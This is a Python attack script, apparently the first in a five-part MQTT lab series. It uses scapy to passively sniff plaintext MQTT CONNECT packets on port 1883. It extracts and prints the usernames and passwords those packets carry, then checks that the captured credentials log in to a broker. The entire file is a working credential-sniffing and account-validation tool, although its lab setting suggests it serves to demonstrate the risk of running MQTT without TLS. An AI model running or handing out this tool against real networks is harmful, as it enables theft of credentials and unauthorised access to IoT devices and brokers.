#!/usr/bin/env python3
"""
Attack 1/5: cleartext credential sniff (MQTT 3.1/3.1.1).

SNIFF. With no TLS, every MQTT CONNECT crosses the wire in cleartext. A
passive capture on tcp/<PORT> yields a real username + password.

Usage:
  # sniff creds live, then confirm they authenticate
  uv run python3 cleartext_credential_sniff.py

  # skip sniffing. Confirm a known login instead
  uv run python3 cleartext_credential_sniff.py --user owner
  # (--user reads the password from $MQTT_SNIFFED_PASSWORD or prompts)
"""

import argparse
import getpass
import os
import sys
from typing import Dict, Optional

from attacks.attacks_utils import preflight
from attacks.attack1_authentication_without_encryption.mqtt_connect_parser import Creds, parse_connect

BROKER_IP: str = "192.168.0.16"
PORT: int = 1883                         # plaintext -- no TLS in this scenario

IFACE: Optional[str] = "en0"             # live-sniff interface
SNIFF_COUNT: int = 1                     # stop sniffing after this many distinct creds
SNIFF_TIMEOUT: int = 120                 # live-sniff timeout, seconds


def _creds_from_packet(pkt) -> Optional[Creds]:
    from scapy.packet import Raw
    if not pkt.haslayer(Raw):
        return None
    creds = parse_connect(bytes(pkt[Raw].load))
    if creds and creds[0]:          # only CONNECTs that actually carry a username
        return creds
    return None

def sniff_live(iface: Optional[str], count: int, timeout: int) -> Dict[str, Optional[str]]:
    """Live-capture MQTT CONNECTs on tcp/<PORT> and return {username: password}."""
    from scapy.all import sniff

    found: Dict[str, Optional[str]] = {}

    def cb(pkt) -> None:
        creds = _creds_from_packet(pkt)
        if not creds:
            return
        username, password = creds
        if username and username not in found:
            found[username] = password
            print(f"[sniff] captured cleartext CONNECT creds -> {username!r}:{password!r}", file=sys.stderr, flush=True)

    print(f"[sniff] listening on {iface or 'default iface'} for CONNECTs to tcp/{PORT} "
          f"(up to {count}, {timeout}s)...", file=sys.stderr, flush=True)
    sniff(iface=iface, filter=f"tcp port {PORT}", prn=cb, store=False, timeout=timeout, stop_filter=lambda _p: len(found) >= count)
    return found

def obtain_creds(args: argparse.Namespace) -> Optional[Creds]:
    if args.user:
        pw = args.password or os.environ.get("MQTT_SNIFFED_PASSWORD") \
            or getpass.getpass(f"MQTT password for {args.user!r}: ")
        return args.user, pw
    found = sniff_live(IFACE, SNIFF_COUNT, SNIFF_TIMEOUT)
    if not found:
        return None
    user = next(iter(found))
    return user, found[user]

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description="no-TLS cleartext credential sniff (sniff creds, confirm they authenticate)")
    p.add_argument("--user", help="skip sniffing; use this username")
    p.add_argument("--password", help="password for --user (else $MQTT_SNIFFED_PASSWORD / prompt)")
    return p.parse_args()

def main() -> int:
    args = parse_args()

    print("=" * 50, file=sys.stderr, flush=True)
    print(" no-TLS cleartext credential sniff", file=sys.stderr, flush=True)
    print(f" Target : {BROKER_IP}:{PORT} (plaintext)", file=sys.stderr, flush=True)
    print("=" * 50, file=sys.stderr, flush=True)

    creds = obtain_creds(args)
    if creds is None or not creds[0]:
        print("[ABORT] no credentials captured. Ensure a device/user CONNECTs while "
              "sniffing, that you can see the traffic, and "
              "that the broker is the no-TLS scenario on tcp/%d." % PORT, file=sys.stderr, flush=True)
        return 1

    user, password = creds
    if not password or not user:
        print(f"[ABORT] no password or no user found. nothing to confirm.", file=sys.stderr, flush=True)
        return 1

    if not preflight(BROKER_IP, PORT, user, password, ca_file_path=None):
        print("[ABORT] the captured/given credentials did not authenticate.", file=sys.stderr, flush=True)
        return 1

    print(f"[done] {user!r}'s credentials authenticate against the broker in the clear.", file=sys.stderr, flush=True)
    return 0

if __name__ == "__main__":
    sys.exit(main())
